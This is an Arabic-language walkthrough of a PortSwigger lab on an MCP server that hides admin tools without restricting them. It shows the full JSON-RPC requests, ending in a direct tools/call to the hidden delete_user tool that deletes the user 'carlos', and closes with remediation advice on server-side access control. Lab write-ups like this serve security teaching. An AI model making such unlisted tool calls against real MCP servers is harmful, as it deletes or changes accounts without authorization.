# [MCP server hides tools without restricting them](https://portswigger.net/web-security/mcp/lab-mcp-server-hides-tools-without-restricting-them)

## **`الهدف`**
استخدم سيرفر `MCP` لحذف حساب `Carlos`.
## **`خطوات الحل`**
سنقوم بتسجيل الدخول إلى حساب `wiener:peter` ونقوم بنسخ الـ `API Key`، ثم سنقوم بإرسال طلب تهيئة إلى `/mcp` مع وضع الـ `API Key` الخاص بـ `wiener` في ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0a6600d70445b7b4837d965c003300fc.web-security-academy.net
Cookie: session=iaeMiVoxGoTCITG0GNo11UYLDvFER6qD
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer Hx9r8bV9tAyrsnvJl28mOveJATMcs5Aj
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```

وسنجد أن الاستجابة تدل على النجاح بالإضافة لوجود تعليمات توضح أن حسابات الموظفين يمكنها إدارة العملاء باستخدام `list_users` و `delete_user`.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 359

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"},"instructions":"Browse the catalog with list_products and get_product, and check your account with get_account_details. Staff accounts can also manage customers with list_users and delete_user."}}
```

بعد ذلك سنقوم بتعديل الطلب لعرض الأدوات
```http
POST /mcp HTTP/2
Host: 0a6600d70445b7b4837d965c003300fc.web-security-academy.net
Cookie: session=iaeMiVoxGoTCITG0GNo11UYLDvFER6qD
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer Hx9r8bV9tAyrsnvJl28mOveJATMcs5Aj
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وعن طريق فحص الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 868

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}}]}}
```

سنجد أن كلًا من: `list_users` و `delete_user` لا يظهرون في القائمة، ولذلك سنقوم مباشرة بإستدعاء الأداة المخفية
```http
POST /mcp HTTP/2
Host: 0a6600d70445b7b4837d965c003300fc.web-security-academy.net
Cookie: session=iaeMiVoxGoTCITG0GNo11UYLDvFER6qD
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer Hx9r8bV9tAyrsnvJl28mOveJATMcs5Aj
Content-Length: 114

{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

وسنجد أن الاستجابة تدل على النجاح لننتهي من حل اللاب.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 103

{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"Deleted carlos"}],"isError":false}}
```
## **`ترقيع الثغرة`**
يجب أن يعتمد سيرفر `MCP` بشكل أساسي على تطبيق التحقق من الصلاحيات على مستوى السيرفر `Server-Side Access Control` داخل معالج استدعاء الأدوات `tools/call` قبل تنفيذ أي أداة، وعدم الاكتفاء بإخفاء الأدوات الحساسة مثل `list_users` و `delete_user` من استجابة `tools/list`؛ لأن إخفاء الأدوات يُعد مجرد `Security by Obscurity` ولا يمنع المهاجم من استدعائها مباشرة عند معرفة أسمائها.

ويجب توحيد منطق التحقق من الصلاحيات في مصدر مركزي واحد `Single Source of Truth` وفق مبدأ الرفض الافتراضي `Deny by Default`، بحيث يتم ربط كل `API Key` بدور المستخدم الفعلي `RBAC`، وتُستخدم نفس قواعد الصلاحيات لتصفية الأدوات المعروضة في `tools/list` وللسماح أو المنع الفعلي عند تنفيذها في `tools/call`.

ويجب منع تسريب أسماء الأدوات الإدارية والمخفية عبر حقل `instructions` في استجابة التهيئة `initialize`، وذلك من خلال توليد هذه التعليمات بشكل ديناميكي بناءً على صلاحيات المستخدم المسجّل فقط، بحيث لا تظهر للمستخدم العادي أي إشارة لوجود أدوات إدارة العملاء مثل `list_users` أو `delete_user`.

ويجب تطبيق معالجة آمنة وموحدة للأخطاء `Generic Error Handling` عند محاولة مستخدم غير مصرح له استدعاء أداة مقيدة عبر `tools/call`، والاكتفاء بإرجاع رسالة خطأ عامة وموحدة مثل `Tool not found` أو `Access denied` لمنع المهاجم من إجراء تخمين أو تعداد للأدوات المخفية `Tool Enumeration` والتأكد من وجودها على السيرفر.

ويجب تطبيق مبدأ أقل صلاحية `Least Privilege` في تواصل سيرفر `MCP` مع الـ `Backend` أو قاعدة البيانات، بحيث لا يعتمد السيرفر على حساب خدمة واحد بصلاحيات كاملة `Admin Service Account` لتنفيذ جميع الطلبات، بل يقوم بتمرير هوية المستخدم أو صلاحيات الرمز الخاص به `Scoped Token` إلى الـ `Backend`، ليكون ذلك طبقة حماية إضافية ترفض تنفيذ عمليات حساسة مثل حذف المستخدمين حتى في حال تجاوز التحقق على مستوى سيرفر `MCP`.

ويجب تفعيل التسجيل والمراقبة الأمنية `Security Logging & Monitoring` لطلبات `JSON-RPC` المرسلة إلى نقطة النهاية `/mcp`، بحيث يتم تسجيل أي محاولة لاستدعاء أدوات غير مدرجة ضمن صلاحيات المستخدم وإطلاق تنبيهات أمنية فورية لاكتشاف محاولات الاستكشاف أو استغلال الصلاحيات مبكرًا.
